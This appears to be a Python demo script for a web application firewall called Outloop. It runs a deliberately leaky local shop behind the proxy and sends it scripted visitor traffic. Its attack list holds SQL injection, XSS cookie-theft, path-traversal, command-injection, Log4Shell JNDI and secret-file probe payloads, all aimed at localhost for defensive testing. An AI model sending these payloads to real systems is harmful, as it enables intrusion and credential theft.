"""Runs the whole bench on this computer: the leaky shop, Outloop in front of it, the console, and some visitors.

    python -m bench.demo             play visitors for as long as it runs
    python -m bench.demo --quiet     only start the servers

The visitors are scripted. Their addresses come from the ranges reserved for documentation.
"""

import argparse
import asyncio
import contextlib
import random

import aiohttp
from aiohttp import web
from yarl import URL

from bench import target
from outloop import config, console, proxy

BROWSER = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
GOOD = [
    "/",
    "/search?q=mug",
    "/search?q=canvas+tote",
    "/search?q=gift%20for%20mum%20%26%20dad",
    "/help?page=returns.txt",
    "/search?q=apron",
    "/search?q=socks+%28wool%29",
    "/search?q=select+a+notebook",
]
REVIEWS = ["Lovely mug, 5/5. I'd buy it again!", "Too small; it doesn't hold a pint.", "Great value <3", "My wife's favourite, and she's picky -- really."]
BAD = [
    "/search?q=%27%20UNION%20SELECT%20email,password%20FROM%20users--",
    "/search?q=1%27%20OR%20%271%27=%271",
    "/search?q=%27;WAITFOR%20DELAY%20%270:0:5%27--",
    "/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E",
    "/search?q=%22%3E%3Cimg%20src=x%20onerror=alert(1)%3E",
    "/help?page=../secret.txt",
    "/help?page=..%252f..%252fetc%252fpasswd",
    "/search?q=;cat%20/etc/passwd",
    "/search?q=$%7Bjndi:ldap://203.0.113.9/a%7D",
    "/.env",
    "/.git/config",
    "/search?q=%7B%7B7*7%7D%7D",
]


async def visit(session: aiohttp.ClientSession, base: str, rng: random.Random) -> None:
    kind = rng.random()
    visitor = {"X-Forwarded-For": f"198.51.100.{rng.randrange(1, 60)}", "User-Agent": BROWSER}
    attacker = {"X-Forwarded-For": f"203.0.113.{rng.randrange(1, 6)}", "User-Agent": rng.choice([BROWSER, "curl/8.9.1", "python-requests/2.32"])}
    if kind < 0.66:
        request = session.get(URL(base + rng.choice(GOOD), encoded=True), headers=visitor)
    elif kind < 0.78:
        request = session.post(base + "/review", json={"text": rng.choice(REVIEWS)}, headers=visitor)
    elif kind < 0.96:
        request = session.get(URL(base + rng.choice(BAD), encoded=True), headers=attacker)
    elif kind < 0.98:
        request = session.post(base + "/review", json={"text": "<svg onload=alert(1)>"}, headers=attacker)
    else:
        request = session.get(base + "/", headers={**attacker, "User-Agent": "sqlmap/1.8.2#stable (https://sqlmap.org)"})
    async with request as response:
        await response.read()


async def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--quiet", action="store_true")
    parser.add_argument("--port", type=int, default=8080, help="Outloop's port. The shop uses 3000 and the console 9000.")
    parser.add_argument("--token", default="", help="console token, random when left out")
    options = parser.parse_args()
    shop = web.AppRunner(target.app(), access_log=None)
    await shop.setup()
    await web.TCPSite(shop, "127.0.0.1", 3000).start()
    waf = proxy.Proxy(
        config.parse(f'upstream = "http://127.0.0.1:3000"\nlisten = "127.0.0.1:{options.port}"\ntrusted_proxies = ["127.0.0.1"]\n[log]\nfile = ""')
    )
    await proxy.serve(waf)
    panel = console.Console(waf, options.token)
    await console.serve(panel, 9000)
    print(
        f"Shop without protection: http://127.0.0.1:3000\nShop behind Outloop:     http://127.0.0.1:{options.port}\nConsole:                 http://127.0.0.1:9000/#{panel.token}",
        flush=True,
    )
    rng = random.Random(3)
    async with aiohttp.ClientSession() as session:
        while True:
            if not options.quiet:
                await visit(session, f"http://127.0.0.1:{options.port}", rng)
            await asyncio.sleep(rng.uniform(0.1, 0.9))


if __name__ == "__main__":
    with contextlib.suppress(KeyboardInterrupt):
        asyncio.run(main())
